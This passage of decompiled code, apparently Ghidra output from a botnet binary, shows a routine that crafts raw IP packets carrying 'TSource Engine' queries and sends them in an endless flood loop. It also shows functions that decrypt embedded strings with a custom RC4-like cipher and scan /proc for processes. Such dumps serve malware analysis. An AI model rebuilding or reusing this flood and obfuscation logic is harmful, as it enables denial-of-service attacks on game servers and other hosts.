          FUN_00061b28(puVar8 + 1,0,0x5e4);
          puVar8[4] = 0x1140;
          *puVar8 = 0x45;
          *(undefined4 *)(puVar8 + 8) = *(undefined4 *)(iVar7 + iVar35);
          puVar8[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar33 = DAT_000872c0 ^ DAT_000872d0;
          uVar28 = DAT_000872c4 ^ DAT_000872d4;
          uVar19 = DAT_000872c8 ^ DAT_000872b8;
          DAT_000872c8 = uVar19 ^ DAT_000872c0 << 0x11;
          uVar23 = DAT_000872cc ^ DAT_000872bc;
          DAT_000872d0 = uVar28 << 0xd | uVar33 >> 0x13;
          DAT_000872d4 = uVar33 << 0xd | uVar28 >> 0x13;
          DAT_000872cc = uVar23 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
          DAT_000872b8 = uVar33 ^ DAT_000872b8;
          DAT_000872bc = uVar28 ^ DAT_000872bc;
          DAT_000872c0 = uVar19 ^ DAT_000872c0;
          DAT_000872c4 = uVar23 ^ DAT_000872c4;
          uVar9 = FUN_00052090();
          *(undefined4 *)(puVar8 + 6) = uVar9;
          iVar35 = iVar35 + 0x18;
          iVar7 = *(int *)(param_1 + 0xc);
          iVar34 = iVar34 + 1;
          uVar1 = s_TSource_Engine_0001566c._4_8_;
          uVar2 = _DAT_00015668;
        } while (iVar34 < iVar7);
      }
      do {
        if (0 < iVar7) {
          local_6c = 0;
          do {
            uVar19 = DAT_000872c0 ^ DAT_000872d0;
            local_60 = DAT_000872c4 ^ DAT_000872d4;
            local_5c = uVar19 << 0xd | local_60 >> 0x13;
            local_64 = local_60 << 0xd | uVar19 >> 0x13;
            local_54 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            uVar23 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
            puVar20 = (uint *)(*(int *)(param_1 + 0x14) + local_6c * 0x18);
            local_60 = local_60 ^ DAT_000872bc;
            uVar19 = uVar19 ^ DAT_000872b8;
            local_58 = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0 << 0x11;
            local_68 = DAT_000872c8 ^ DAT_000872b8 ^ DAT_000872c0;
            puVar8 = *(undefined2 **)(iVar5 + local_6c * 4);
            puVar10 = (undefined8 *)(puVar8 + 0xe);
            switch(DAT_000872d0 + DAT_000872b8 & 3) {
            case 0:
              *puVar10 = uVar2;
              *(undefined8 *)(puVar8 + 0x12) = uVar1;
              *(undefined4 *)((int)puVar8 + 0x2b) = 0x656e69;
              local_50 = 0x13;
              break;
            case 1:
              *(undefined1 *)(puVar8 + 0x10) = 0x55;
              *(undefined4 *)puVar10 = 0xffffffff;
              *(uint *)((int)puVar8 + 0x21) = local_64 + uVar19;
              uVar33 = local_54 ^ local_60;
              local_54 = uVar33 ^ (uVar23 << 0x11 | local_68 >> 0xf);
              uVar28 = local_68 ^ local_64;
              uVar21 = uVar23 ^ local_5c;
              uVar23 = uVar33 ^ uVar23;
              local_5c = uVar28 << 0xd | uVar21 >> 0x13;
              local_60 = uVar21 ^ local_60;
              local_64 = uVar21 << 0xd | uVar28 >> 0x13;
              uVar33 = local_58 ^ uVar19;
              local_50 = 9;
              local_58 = uVar33 ^ local_68 << 0x11;
              local_68 = uVar33 ^ local_68;
              uVar19 = uVar28 ^ uVar19;
              break;
            case 2:
              *(undefined1 *)(puVar8 + 0x10) = 0x56;
              *(undefined4 *)puVar10 = 0xffffffff;
              *(uint *)((int)puVar8 + 0x21) = local_64 + uVar19;
              local_64 = local_68 ^ local_64;
              DAT_000872b8 = local_64 ^ uVar19;
              uVar28 = uVar23 ^ local_5c;
              DAT_000872bc = uVar28 ^ local_60;
              DAT_000872c4 = local_54 ^ local_60 ^ uVar23;
              DAT_000872c0 = local_58 ^ uVar19 ^ local_68;
              local_54 = local_54 ^ local_60 ^ (uVar23 << 0x11 | local_68 >> 0xf);
              local_5c = local_64 << 0xd | uVar28 >> 0x13;
              local_64 = uVar28 << 0xd | local_64 >> 0x13;
              local_58 = local_58 ^ uVar19 ^ local_68 << 0x11;
              local_50 = 9;
              uVar19 = DAT_000872b8;
              uVar23 = DAT_000872c4;
              local_68 = DAT_000872c0;
              local_60 = DAT_000872bc;
              break;
            case 3:
              *(undefined1 *)(puVar8 + 0x10) = 0x57;
              *(undefined4 *)puVar10 = 0xffffffff;
              local_50 = 9;
            }
            if ((char)puVar20[1] == ' ') {
              local_70 = *puVar20;
              uVar28 = uVar19;
            }
            else {
              bVar24 = 0x20 - (char)puVar20[1];
              uVar28 = FUN_0005db08(-1 << (uint)bVar24);
              uVar33 = puVar20[3];
              local_70 = FUN_0005db08(local_64 + uVar19 & ~(-1 << (uint)bVar24));
              local_70 = local_70 | uVar33 & uVar28;
              puVar20[3] = local_70;
              uVar33 = local_54 ^ local_60;
              *puVar20 = local_70;
              local_54 = uVar33 ^ (uVar23 << 0x11 | local_68 >> 0xf);
              uVar28 = local_68 ^ local_64;
              uVar21 = uVar23 ^ local_5c;
              uVar23 = uVar33 ^ uVar23;
              local_60 = uVar21 ^ local_60;
              local_5c = uVar28 << 0xd | uVar21 >> 0x13;
              local_64 = uVar21 << 0xd | uVar28 >> 0x13;
              uVar28 = uVar28 ^ uVar19;
              uVar19 = local_58 ^ uVar19;
              local_58 = uVar19 ^ local_68 << 0x11;
              local_68 = uVar19 ^ local_68;
            }
            *(uint *)(puVar8 + 8) = local_70;
            puVar8[2] = (short)local_64 + (short)uVar28;
            local_64 = local_68 ^ local_64;
            local_5c = uVar23 ^ local_5c;
            uVar33 = local_5c << 0xd | local_64 >> 0x13;
            uVar26 = local_64 << 0xd | local_5c >> 0x13;
            uVar21 = local_5c ^ local_60;
            local_64 = local_64 ^ uVar28;
            uVar36 = local_54 ^ local_60 ^ uVar23;
            local_5c = local_54 ^ local_60 ^ (uVar23 << 0x11 | local_68 >> 0xf);
            local_60 = local_58 ^ uVar28 ^ local_68 << 0x11;
            local_68 = local_58 ^ uVar28 ^ local_68;
            DAT_000872b8 = local_64;
            DAT_000872bc = uVar21;
            DAT_000872c0 = local_68;
            DAT_000872c4 = uVar36;
            DAT_000872c8 = local_60;
            DAT_000872cc = local_5c;
            DAT_000872d0 = uVar33;
            DAT_000872d4 = uVar26;
            uVar9 = FUN_0005db10(local_50 + 0x1c);
            puVar8[1] = (short)uVar9;
            uVar19 = uVar29;
            local_58 = uVar21;
            local_54 = uVar26;
            if (uVar29 == 0) {
              uVar23 = local_68 ^ uVar33;
              uVar26 = uVar36 ^ uVar26;
              DAT_000872d0 = uVar26 << 0xd | uVar23 >> 0x13;
              DAT_000872d4 = uVar23 << 0xd | uVar26 >> 0x13;
              uVar19 = uVar36 << 0x11;
              uVar36 = local_5c ^ uVar21 ^ uVar36;
              DAT_000872cc = local_5c ^ uVar21 ^ (uVar19 | local_68 >> 0xf);
              DAT_000872b8 = uVar23 ^ local_64;
              DAT_000872bc = uVar26 ^ uVar21;
              DAT_000872c8 = local_60 ^ local_64 ^ local_68 << 0x11;
              local_68 = local_60 ^ local_64 ^ local_68;
              uVar19 = uVar33 + local_64 & 0xffff;
              uVar33 = DAT_000872d0;
              local_64 = DAT_000872b8;
              DAT_000872c0 = local_68;
              DAT_000872c4 = uVar36;
              local_60 = DAT_000872c8;
              local_5c = DAT_000872cc;
              local_58 = DAT_000872bc;
              local_54 = DAT_000872d4;
            }
            uVar3 = FUN_0005db10(uVar19);
            puVar8[10] = uVar3;
            uVar19 = uVar25;
            if (uVar25 == 0) {
              uVar19 = local_68 ^ uVar33;
              DAT_000872c8 = local_60 ^ local_64 ^ local_68 << 0x11;
              DAT_000872c0 = local_60 ^ local_64 ^ local_68;
              DAT_000872b8 = uVar19 ^ local_64;
              DAT_000872cc = local_5c ^ local_58 ^ (uVar36 << 0x11 | local_68 >> 0xf);
              DAT_000872c4 = local_5c ^ local_58 ^ uVar36;
              uVar36 = uVar36 ^ local_54;
              DAT_000872bc = uVar36 ^ local_58;
              DAT_000872d4 = uVar19 << 0xd | uVar36 >> 0x13;
              DAT_000872d0 = uVar36 << 0xd | uVar19 >> 0x13;
              uVar19 = uVar33 + local_64 & 0xffff;
            }
            uVar4 = FUN_0005db10(uVar19);
            puVar8[0xb] = uVar4;
            iVar7 = FUN_0005db10(local_50 + 8);
            puVar8[0xc] = (short)iVar7;
            puVar8[0xd] = 0;
            puVar8[5] = 0;
            iVar34 = FUN_0005dbe8(*puVar8);
            iVar35 = FUN_0005dbe8(puVar8[1]);
            iVar11 = FUN_0005dbe8(puVar8[2]);
            iVar12 = FUN_0005dbe8(puVar8[3]);
            iVar13 = FUN_0005dbe8(puVar8[4]);
            iVar14 = FUN_0005dbe8(puVar8[5]);
            iVar15 = FUN_0005dbe8(puVar8[6]);
            iVar16 = FUN_0005dbe8(puVar8[7]);
            iVar17 = FUN_0005dbe8(puVar8[8]);
            iVar18 = FUN_0005dbe8(puVar8[9]);
            uVar19 = iVar34 + iVar35 + iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17
                     + iVar18;
            if (0xffff < uVar19) {
              do {
                uVar19 = (uVar19 >> 0x10) + (uVar19 & 0xffff);
              } while (uVar19 >> 0x10 != 0);
            }
            puVar8[5] = ~(ushort)uVar19;
            uVar23 = *(uint *)(puVar8 + 6);
            iVar34 = 0;
            uVar19 = local_50 + 10;
            puVar30 = puVar8 + 10;
            do {
              uVar28 = uVar19;
              puVar31 = puVar30 + 1;
              iVar34 = iVar34 + (uint)*puVar30;
              uVar19 = uVar28 - 2;
              puVar30 = puVar31;
            } while (3 < uVar19);
            if (uVar28 == 5) {
              iVar34 = iVar34 + (uint)(byte)*puVar31;
            }
            iVar35 = FUN_0005db10(*(undefined1 *)((int)puVar8 + 9));
            uVar19 = iVar7 + (uVar23 >> 0x10) + (uVar23 & 0xffff) + (local_70 >> 0x10) +
                     (local_70 & 0xffff) + iVar34 + iVar35;
            if (0xffff < uVar19) {
              do {
                uVar19 = (uVar19 >> 0x10) + (uVar19 & 0xffff);
              } while (uVar19 >> 0x10 != 0);
            }
            puVar8[0xd] = ~(ushort)uVar19;
            uVar9 = FUN_0005dbe8(uVar9);
            FUN_0005dc84(iVar6,puVar8,uVar9,0,puVar20 + 2,0x10);
            iVar7 = *(int *)(param_1 + 0xc);
            local_6c = local_6c + 1;
          } while (local_6c < iVar7);
        }
        if (iVar32 != 0) {
          FUN_00063a98(iVar32);
          iVar7 = *(int *)(param_1 + 0xc);
        }
      } while( true );
    }
    FUN_00063784(iVar6);
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_00046180 @ 00046180
// ---------------------------------------------------------

void FUN_00046180(undefined4 param_1,int param_2)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  uint uVar5;
  undefined4 uVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  byte bVar10;
  char cVar11;
  uint uVar12;
  byte *pbVar13;
  undefined1 auStack_438 [512];
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  FUN_00061b28(auStack_438,0,0x200);
  iVar7 = DAT_0008723c;
  if (*(char *)(DAT_0008723c + 0x86) != '\0') {
    FUN_00039b20(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar7 + 0x84);
    pbVar13 = *(byte **)(iVar7 + 0x80);
    FUN_00036ff0(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar9 = 0;
      bVar10 = 0;
      cVar11 = '\0';
      uVar4 = 1;
      do {
        iVar9 = (iVar9 + 1) % 0x100;
        bVar2 = abStack_128[iVar9];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar9 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar9] = abStack_128[bVar10];
        cVar11 = bVar3 + cVar11;
        abStack_128[bVar10] = bVar2;
        uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar5 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar5;
        uVar12 = uVar12 - 1;
        uVar5 = abStack_128
                [(uint)abStack_128[(byte)(cVar11 + bVar10)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar4;
        uVar8 = uVar5 & 0xff;
        *pbVar13 = *pbVar13 ^ (byte)(uVar8 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar8 >> 5));
        pbVar13 = pbVar13 + 1;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar7 + 0x86) = 0;
  }
  uVar6 = FUN_00061fe4(auStack_438,*(undefined4 *)(iVar7 + 0x80));
  FUN_00061c30(uVar6,param_1);
  if (*(char *)(iVar7 + 0xc6) != '\0') {
    FUN_00039b20(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar7 + 0xc4);
    pbVar13 = *(byte **)(iVar7 + 0xc0);
    FUN_00036ff0(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar9 = 0;
      bVar10 = 0;
      cVar11 = '\0';
      uVar4 = 1;
      do {
        iVar9 = (iVar9 + 1) % 0x100;
        bVar2 = abStack_128[iVar9];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar9 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar9] = abStack_128[bVar10];
        cVar11 = bVar3 + cVar11;
        abStack_128[bVar10] = bVar2;
        uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar4) {
          uVar5 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar4 = uVar5;
        uVar12 = uVar12 - 1;
        uVar5 = abStack_128
                [(uint)abStack_128[(byte)(cVar11 + bVar10)] + (uint)abStack_128[sVar1] & 0xff] ^
                uVar4;
        uVar8 = uVar5 & 0xff;
        *pbVar13 = *pbVar13 ^ (byte)(uVar8 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar8 >> 5));
        pbVar13 = pbVar13 + 1;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar7 + 0xc6) = 0;
  }
  FUN_00061c30(auStack_438,*(undefined4 *)(iVar7 + 0xc0));
  iVar7 = FUN_000621e4();
  auStack_438[iVar7] = 0;
  iVar7 = FUN_0005b27c(auStack_438);
  if (iVar7 != -1) {
    uVar6 = FUN_000639c4(iVar7,param_2 + 0x2010,0x1000);
    *(undefined4 *)(param_2 + 0x200c) = uVar6;
    FUN_00063784(iVar7);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_00046444 @ 00046444
// ---------------------------------------------------------

void FUN_00046444(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int iVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  undefined4 *puVar9;
  byte bVar10;
  int *piVar11;
  char cVar12;
  undefined1 *puVar13;
  int iVar14;
  bool bVar15;
  uint uVar16;
  uint uVar17;
  byte *pbVar18;
  uint uVar19;
  byte *pbVar20;
  byte *pbVar21;
  undefined8 uVar22;
  int local_3848;
  int local_3844;
  uint local_3840;
  undefined1 auStack_383c [4096];
  undefined1 auStack_283c [4096];
  uint local_183c;
  undefined1 local_1838 [4096];
  undefined1 auStack_838 [512];
  byte local_638 [512];
  byte abStack_438 [512];
  byte abStack_238 [272];
  byte abStack_128 [260];
  
  iVar14 = (int)DAT_00087240;
  if (DAT_00087240 != (int *)0x0) {
    do {
      iVar14 = *(int *)(iVar14 + 4);
      thunk_FUN_0005b784();
    } while (iVar14 != 0);
  }
  DAT_00087240 = (int *)0x0;
  uVar22 = FUN_00063720();
  pbVar18 = DAT_0008723c;
  DAT_0008729c = (undefined4)((ulonglong)uVar22 >> 0x20);
  DAT_00087298 = (undefined4)uVar22;
  if (DAT_0008723c[0x86] != 0) {
    FUN_00039b20(&local_3848);
    uVar19 = (uint)*(ushort *)(pbVar18 + 0x84);
    pbVar21 = *(byte **)(pbVar18 + 0x80);
    FUN_00036ff0(abStack_438,&local_3848,0x100);
    if (uVar19 != 0) {
      iVar14 = 0;
      bVar10 = 0;
      cVar12 = '\0';
      uVar4 = 1;
      do {
        uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
        iVar14 = (iVar14 + 1) % 0x100;
        bVar2 = abStack_438[iVar14];
        bVar10 = bVar2 + bVar10;
        sVar1 = (short)iVar14 + (ushort)bVar10;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_438[sVar1];
        abStack_438[iVar14] = abStack_438[bVar10];
        cVar12 = bVar3 + cVar12;
        abStack_438[bVar10] = bVar2;
        if (-1 < (int)uVar4) {
          uVar16 = uVar4 >> 0x1f | uVar4 << 1;
        }
        uVar19 = uVar19 - 1;
        uVar4 = abStack_438
                [(uint)abStack_438[(byte)(cVar12 + bVar10)] + (uint)abStack_438[sVar1] & 0xff] ^
                uVar16;
        uVar17 = uVar4 & 0xff;
        *pbVar21 = *pbVar21 ^ (byte)(uVar17 >> 4) ^ ((byte)(uVar4 << 3) | (byte)(uVar17 >> 5));
        pbVar21 = pbVar21 + 1;
        uVar4 = uVar16;
      } while (uVar19 != 0);
    }
    pbVar18[0x86] = 0;
    uVar22 = CONCAT44(DAT_0008729c,DAT_00087298);
  }
  DAT_0008729c = (undefined4)((ulonglong)uVar22 >> 0x20);
  DAT_00087298 = (undefined4)uVar22;
  iVar14 = FUN_0005ac38(*(undefined4 *)(pbVar18 + 0x80));
  if (iVar14 != 0) {
LAB_00046638:
    iVar5 = FUN_0005ac88(iVar14);
    if (iVar5 != 0) {
      pbVar18 = (byte *)(iVar5 + 0x13);
      if (*pbVar18 - 0x30 < 10) {
        iVar5 = FUN_00061198(pbVar18);
        for (piVar11 = DAT_00087240; piVar11 != (int *)0x0; piVar11 = (int *)piVar11[1]) {
          if (*piVar11 == iVar5) goto LAB_00046638;
        }
        FUN_00061b28(&local_3848,0,0x3010);
        iVar6 = FUN_00047248(pbVar18,&local_3848);
        if (((iVar6 != 0) && (iVar6 = FUN_00061fa4(auStack_383c,&DAT_00086c20), iVar6 != 0)) &&
           (iVar6 = FUN_000615ec(auStack_383c), iVar6 != 0)) {
          if ((local_3840 & 2) != 0) {
            local_3844 = local_3844 + 1;
          }
          if ((local_3840 & 4) != 0) {
            local_3844 = local_3844 + 1;
          }
          if ((local_3840 & 1) != 0) {
            local_3844 = local_3844 + 1;
          }
          iVar7 = FUN_0006388c();
          iVar6 = iVar7;
          if (iVar7 == 0) {
            iVar6 = local_3848;
          }
          if (iVar7 == 0 && iVar6 == 1) {
            uVar8 = FUN_000621e4(&DAT_00084c1c);
            iVar6 = FUN_0006229c(auStack_283c,&DAT_00084c1c,uVar8);
            if (iVar6 != 0) {
              local_3844 = local_3844 + 1;
            }
          }
          FUN_00061b28(local_638 + 1,0,0x1ff);
          FUN_00061b28(auStack_838,0,0x200);
          FUN_00061b28(abStack_438,0,0x200);
          pbVar21 = DAT_0008723c;
          if (DAT_0008723c[0x86] != 0) {
            FUN_00039b20(abStack_238);
            uVar19 = (uint)*(ushort *)(pbVar21 + 0x84);
            pbVar20 = *(byte **)(pbVar21 + 0x80);
            FUN_00036ff0(abStack_128,abStack_238,0x100);
            if (uVar19 != 0) {
              iVar6 = 0;
              bVar10 = 0;
              cVar12 = '\0';
              uVar4 = 1;
              do {
                iVar6 = (iVar6 + 1) % 0x100;
                bVar2 = abStack_128[iVar6];
                bVar10 = bVar2 + bVar10;
                sVar1 = (short)iVar6 + (ushort)bVar10;
                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                cVar12 = abStack_128[sVar1] + cVar12;
                abStack_128[iVar6] = abStack_128[bVar10];
                abStack_128[bVar10] = bVar2;
                uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                if (-1 < (int)uVar4) {
                  uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                }
                uVar19 = uVar19 - 1;
                uVar4 = (abStack_128
                         [(uint)abStack_128[(byte)(cVar12 + bVar10)] + (uint)abStack_128[sVar1] &
                          0xff] ^ uVar16) & 0xff;
                *pbVar20 = *pbVar20 ^ (byte)(uVar4 >> 4) ^
                           ((byte)((abStack_128
                                    [(uint)abStack_128[(byte)(cVar12 + bVar10)] +
                                     (uint)abStack_128[sVar1] & 0xff] ^ uVar16) << 3) |
                           (byte)(uVar4 >> 5));
                pbVar20 = pbVar20 + 1;
                uVar4 = uVar16;
              } while (uVar19 != 0);
            }
            pbVar21[0x86] = 0;
          }
          uVar8 = FUN_00061fe4(abStack_438,*(undefined4 *)(pbVar21 + 0x80));
          FUN_00061c30(uVar8,pbVar18);
          if (pbVar21[0xee] != 0) {
            FUN_00039b20(abStack_238);
            uVar19 = (uint)*(ushort *)(pbVar21 + 0xec);
            pbVar20 = *(byte **)(pbVar21 + 0xe8);
            FUN_00036ff0(abStack_128,abStack_238,0x100);
            if (uVar19 != 0) {
              iVar6 = 0;
              bVar10 = 0;
              cVar12 = '\0';
              uVar4 = 1;
              do {
                iVar6 = (iVar6 + 1) % 0x100;
                bVar2 = abStack_128[iVar6];
                bVar10 = bVar2 + bVar10;
                sVar1 = (short)iVar6 + (ushort)bVar10;
                sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                cVar12 = abStack_128[sVar1] + cVar12;
                abStack_128[iVar6] = abStack_128[bVar10];
                abStack_128[bVar10] = bVar2;
                uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                if (-1 < (int)uVar4) {
                  uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                }
                uVar19 = uVar19 - 1;
                uVar4 = (abStack_128
                         [(uint)abStack_128[(byte)(cVar12 + bVar10)] + (uint)abStack_128[sVar1] &
                          0xff] ^ uVar16) & 0xff;
                *pbVar20 = *pbVar20 ^ (byte)(uVar4 >> 4) ^
                           ((byte)((abStack_128
                                    [(uint)abStack_128[(byte)(cVar12 + bVar10)] +
                                     (uint)abStack_128[sVar1] & 0xff] ^ uVar16) << 3) |
                           (byte)(uVar4 >> 5));
                pbVar20 = pbVar20 + 1;
                uVar4 = uVar16;
              } while (uVar19 != 0);
            }
            pbVar21[0xee] = 0;
          }
          pbVar20 = abStack_128;
          FUN_00061c30(abStack_438,*(undefined4 *)(pbVar21 + 0xe8));
          iVar6 = FUN_0005ac38();
          if (iVar6 != 0) {
            bVar15 = false;
            iVar7 = FUN_0005ac88(iVar6);
            while (iVar7 != 0) {
              bVar15 = (bool)(*(byte *)(iVar7 + 0x13) - 0x30 < 10 | bVar15);
              iVar7 = FUN_0005ac88(iVar6);
            }
            FUN_0005abe4(iVar6);
            pbVar21 = DAT_0008723c;
            if (bVar15) {
              local_638[0] = 0;
              if (DAT_0008723c[0x86] != 0) {
                FUN_00039b20(abStack_438);
                uVar19 = (uint)*(ushort *)(pbVar21 + 0x84);
                pbVar20 = *(byte **)(pbVar21 + 0x80);
                FUN_00036ff0(abStack_238,abStack_438,0x100);
                if (uVar19 != 0) {
                  iVar6 = 0;
                  bVar10 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    iVar6 = (iVar6 + 1) % 0x100;
                    bVar2 = abStack_238[iVar6];
                    bVar10 = bVar2 + bVar10;
                    sVar1 = (short)iVar6 + (ushort)bVar10;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    bVar3 = abStack_238[sVar1];
                    abStack_238[iVar6] = abStack_238[bVar10];
                    cVar12 = bVar3 + cVar12;
                    abStack_238[bVar10] = bVar2;
                    uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    if (-1 < (int)uVar4) {
                      uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar19 = uVar19 - 1;
                    uVar4 = (abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar10)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar16) & 0xff;
                    *pbVar20 = *pbVar20 ^ (byte)(uVar4 >> 4) ^
                               ((byte)((abStack_238
                                        [(uint)abStack_238[(byte)(cVar12 + bVar10)] +
                                         (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                               (byte)(uVar4 >> 5));
                    pbVar20 = pbVar20 + 1;
                    uVar4 = uVar16;
                  } while (uVar19 != 0);
                }
                pbVar21[0x86] = 0;
              }
              uVar8 = FUN_00061fe4(local_638,*(undefined4 *)(pbVar21 + 0x80));
              FUN_00061c30(uVar8,pbVar18);
              if (pbVar21[0xee] != 0) {
                FUN_00039b20(abStack_438);
                uVar19 = (uint)*(ushort *)(pbVar21 + 0xec);
                pbVar20 = *(byte **)(pbVar21 + 0xe8);
                FUN_00036ff0(abStack_238,abStack_438,0x100);
                if (uVar19 != 0) {
                  iVar6 = 0;
                  bVar10 = 0;
                  cVar12 = '\0';
                  uVar4 = 1;
                  do {
                    uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                    iVar6 = (iVar6 + 1) % 0x100;
                    bVar2 = abStack_238[iVar6];
                    bVar10 = bVar2 + bVar10;
                    sVar1 = (short)iVar6 + (ushort)bVar10;
                    sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                    bVar3 = abStack_238[sVar1];
                    abStack_238[iVar6] = abStack_238[bVar10];
                    cVar12 = bVar3 + cVar12;
                    abStack_238[bVar10] = bVar2;
                    if (-1 < (int)uVar4) {
                      uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                    }
                    uVar19 = uVar19 - 1;
                    uVar17 = abStack_238
                             [(uint)abStack_238[(byte)(cVar12 + bVar10)] + (uint)abStack_238[sVar1]
                              & 0xff] ^ uVar16;
                    uVar4 = uVar17 & 0xff;
                    *pbVar20 = *pbVar20 ^ (byte)(uVar4 >> 4) ^
                               ((byte)(uVar17 << 3) | (byte)(uVar4 >> 5));
                    pbVar20 = pbVar20 + 1;
                    uVar4 = uVar16;
                  } while (uVar19 != 0);
                }
                pbVar21[0xee] = 0;
              }
              FUN_00061c30(local_638,*(undefined4 *)(pbVar21 + 0xe8));
              iVar6 = FUN_000621e4();
              pbVar21 = local_638 + iVar6;
              pbVar21[0] = 0x2f;
              pbVar21[1] = 0;
              iVar6 = FUN_000621e4(local_638);
              pbVar21 = local_638 + iVar6;
              pbVar21[0] = 0x30;
              pbVar21[1] = 0;
              puVar9 = (undefined4 *)FUN_0005b1c0();
              *puVar9 = 0;
              iVar6 = FUN_000639f8(local_638,auStack_838,0x1ff);
              pbVar21 = DAT_0008723c;
              if (iVar6 < 1) {
                local_638[0] = 0;
                if (DAT_0008723c[0x86] != 0) {
                  FUN_00039b20(abStack_438);
                  uVar19 = (uint)*(ushort *)(pbVar21 + 0x84);
                  pbVar20 = *(byte **)(pbVar21 + 0x80);
                  FUN_00036ff0(abStack_238,abStack_438,0x100);
                  if (uVar19 != 0) {
                    iVar6 = 0;
                    bVar10 = 0;
                    cVar12 = '\0';
                    uVar4 = 1;
                    do {
                      iVar6 = (iVar6 + 1) % 0x100;
                      bVar2 = abStack_238[iVar6];
                      bVar10 = bVar2 + bVar10;
                      sVar1 = (short)iVar6 + (ushort)bVar10;
                      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
                      bVar3 = abStack_238[sVar1];
                      abStack_238[iVar6] = abStack_238[bVar10];
                      cVar12 = bVar3 + cVar12;
                      abStack_238[bVar10] = bVar2;
                      uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                      if (-1 < (int)uVar4) {
                        uVar16 = uVar4 >> 0x1f | uVar4 << 1;
                      }
                      uVar19 = uVar19 - 1;
                      uVar4 = (abStack_238
                               [(uint)abStack_238[(byte)(cVar12 + bVar10)] +
                                (uint)abStack_238[sVar1] & 0xff] ^ uVar16) & 0xff;
                      *pbVar20 = *pbVar20 ^ (byte)(uVar4 >> 4) ^
                                 ((byte)((abStack_238
                                          [(uint)abStack_238[(byte)(cVar12 + bVar10)] +
                                           (uint)abStack_238[sVar1] & 0xff] ^ uVar16) << 3) |
                                 (byte)(uVar4 >> 5));
                      pbVar20 = pbVar20 + 1;
                      uVar4 = uVar16;
                    } while (uVar19 != 0);
                  }
                  pbVar21[0x86] = 0;
                }
                uVar8 = FUN_00061fe4(local_638,*(undefined4 *)(pbVar21 + 0x80));
                FUN_00061c30(uVar8,pbVar18);
                if (pbVar21[0xee] != 0) {
                  FUN_00039b20(abStack_438);
                  uVar19 = (uint)*(ushort *)(pbVar21 + 0xec);
                  pbVar20 = *(byte **)(pbVar21 + 0xe8);
                  FUN_00036ff0(abStack_238,abStack_438,0x100);
                  if (uVar19 != 0) {
                    iVar6 = 0;
                    bVar10 = 0;
                    cVar12 = '\0';
                    uVar4 = 1;
                    do {
                      uVar16 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
                      iVar6 = (iVar6 + 1) % 0x100;
                      bVar2 = abStack_238[iVar6];
                      bVar10 = bVar2 + bVar10;
                      sVar1 = (short)iVar6 + (ushort)bVar10;
                      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
